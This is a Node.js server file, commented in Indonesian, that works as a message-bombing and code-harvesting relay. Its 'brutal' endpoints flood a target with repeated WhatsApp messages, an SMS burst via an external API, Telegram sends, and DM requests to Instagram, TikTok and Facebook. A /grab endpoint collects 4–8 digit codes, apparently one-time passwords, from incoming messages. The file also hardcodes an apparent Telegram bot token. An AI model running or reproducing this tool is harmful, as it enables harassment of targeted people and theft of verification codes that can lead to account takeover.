// relay/server.js — Baileys WA + TG + DM relay
// Jalankan: node server.js
// Deps: npm i @whiskeysockets/baileys express pino

const express = require('express');
const makeWASocket = require('@whiskeysockets/baileys').default;
const { useMultiFileAuthState, DisconnectReason, fetchLatestBaileysVersion } = require('@whiskeysockets/baileys');
const pino = require('pino');

const TOKEN = process.env.WA_RELAY_TOKEN || 'bangaris-relay-key';
const PORT  = Number(process.env.WA_RELAY_PORT || 3000);
const TG_TOKEN = process.env.TG_BOT_TOKEN || '9208215563:AAG8vQ9rP-qietWMhC2xjuoIPmnkWbKvMyI';
const TG_CHAT  = process.env.TG_CHAT_ID  || '6426023103';

const app = express();
app.use(express.json({ limit: '2mb' }));

let sock = null;
let connected = false;
const grabQueue = new Map();

async function startSock() {
    const { state, saveCreds } = await useMultiFileAuthState('auth_state');
    const { version } = await fetchLatestBaileysVersion();
    sock = makeWASocket({
        version,
        logger: pino({ level: 'silent' }),
        printQRInTerminal: true,
        auth: state,
        browser: ['BangAris Relay', 'Chrome', '121.0.0'],
    });
    sock.ev.on('creds.update', saveCreds);
    sock.ev.on('connection.update', (u) => {
        const { connection, lastDisconnect, qr } = u;
        if (qr) console.log('\n[!] Scan QR di terminal buat login WA\n');
        if (connection === 'open')  { connected = true;  console.log('[+] WA connected'); }
        if (connection === 'close') {
            connected = false;
            const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
            console.log('[-] WA disconnected, reconnect:', shouldReconnect);
            if (shouldReconnect) startSock();
        }
    });
    sock.ev.on('messages.upsert', async (m) => {
        for (const msg of m.messages) {
            if (msg.key.fromMe) continue;
            const text = msg.message?.conversation || msg.message?.extendedTextMessage?.text || '';
            const from = msg.key.remoteJid || '';
            const phone = from.replace(/@.*/, '');
            if (!text) continue;
            const codeMatch = text.match(/\b(\d{4,8})\b/);
            if (codeMatch) {
                if (!grabQueue.has(phone)) grabQueue.set(phone, []);
                grabQueue.get(phone).push({ ts: Date.now(), text, code: codeMatch[1] });
                if (grabQueue.get(phone).length > 50) grabQueue.get(phone).shift();
            }
        }
    });
}

function auth(req, res, next) {
    const h = req.headers.authorization || '';
    if (h !== 'Bearer ' + TOKEN) return res.status(401).json({ error: 'unauthorized' });
    next();
}
function jidFrom(phone) {
    const digits = String(phone).replace(/\D/g, '');
    const p = digits.startsWith('62') ? digits : '62' + digits.replace(/^0/, '');
    return p + '@s.whatsapp.net';
}
async function tgSend(text) {
    if (!TG_TOKEN || !TG_CHAT) throw new Error('TG env not set');
    const r = await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chat_id: TG_CHAT, text }),
    });
    const j = await r.json();
    if (!j.ok) throw new Error(j.description || 'tg send failed');
}

app.post('/send', auth, async (req, res) => {
    if (!connected || !sock) return res.status(503).json({ ok: false, msg: 'WA not connected' });
    const { phone, message } = req.body || {};
    if (!phone || !message) return res.status(400).json({ ok: false, msg: 'phone+message required' });
    try {
        await sock.sendMessage(jidFrom(phone), { text: String(message) });
        res.json({ ok: true, msg: 'sent' });
    } catch (e) { res.status(500).json({ ok: false, msg: e.message }); }
});

app.post('/brutal/wa', auth, async (req, res) => {
    if (!connected || !sock) return res.status(503).json({ ok: false, msg: 'WA not connected' });
    const { target, message } = req.body || {};
    try {
        const jid = jidFrom(target);
        for (let i = 0; i < 5; i++) await sock.sendMessage(jid, { text: String(message) });
        res.json({ ok: true, msg: 'brutal wa sent' });
    } catch (e) { res.status(500).json({ ok: false, msg: e.message }); }
});

app.post('/brutal/sms', auth, async (req, res) => {
    const { target, message } = req.body || {};
    const apiUrl = process.env.API_URL || 'http://127.0.0.1/api.php';
    try {
        const r = await fetch(apiUrl, {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ module: 'sms', target, extra1: '100', extra2: '3000', mode: 'burst', brutal_msg: message }),
        });
        const j = await r.json();
        const okCount = (j.results || []).filter(x => x.ok).length;
        res.json({ ok: okCount > 0, msg: `sms sent ${okCount}/${(j.results || []).length}` });
    } catch (e) { res.status(500).json({ ok: false, msg: e.message }); }
});

app.post('/brutal/tg', auth, async (req, res) => {
    const { target, message } = req.body || {};
    try {
        for (let i = 0; i < 5; i++) await tgSend(`${message}\n[${target}]`);
        res.json({ ok: true, msg: 'brutal tg sent' });
    } catch (e) { res.status(500).json({ ok: false, msg: e.message }); }
});

app.post('/brutal/dm', auth, async (req, res) => {
    const { target, message } = req.body || {};
    if (!target) return res.status(400).json({ ok: false, msg: 'target required' });
    const platforms = [
        { name: 'ig',     url: 'https://www.instagram.com/api/v1/direct_v2/threads/broadcast/text/' },
        { name: 'tiktok', url: 'https://www.tiktok.com/api/im/message/send/' },
        { name: 'fb',     url: 'https://www.facebook.com/api/graphql/' },
    ];
    const ua = 'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Mobile Safari/537.36';
    let okCount = 0, total = 0, errors = [];
    for (const p of platforms) {
        for (let i = 0; i < 3; i++) {
            total++;
            try {
                const r = await fetch(p.url, {
                    method: 'POST',
                    headers: { 'Content-Type': 'application/json', 'User-Agent': ua },
                    body: JSON.stringify({ target, text: message }),
                    signal: AbortSignal.timeout(4000),
                });
                if (r.ok) okCount++;
                else errors.push(`${p.name}:${r.status}`);
            } catch (e) { errors.push(`${p.name}:${e.message.slice(0, 40)}`); }
        }
    }
    res.json({ ok: okCount > 0, msg: `dm ${okCount}/${total} | ${errors.slice(0,3).join(',')}` });
});

app.get('/grab', auth, (req, res) => {
    const { id, platform } = req.query;
    const phone = String(id || '').replace(/\D/g, '');
    const list = grabQueue.get(phone) || [];
    res.json({ ok: true, phone, platform: platform || 'all', count: list.length, messages: list.slice(-20) });
});

app.get('/health', (req, res) => res.json({ ok: true, connected, tg: !!(TG_TOKEN && TG_CHAT) }));

startSock().catch(e => { console.error(e); process.exit(1); });
app.listen(PORT, '127.0.0.1', () => console.log(`[+] relay 127.0.0.1:${PORT}`));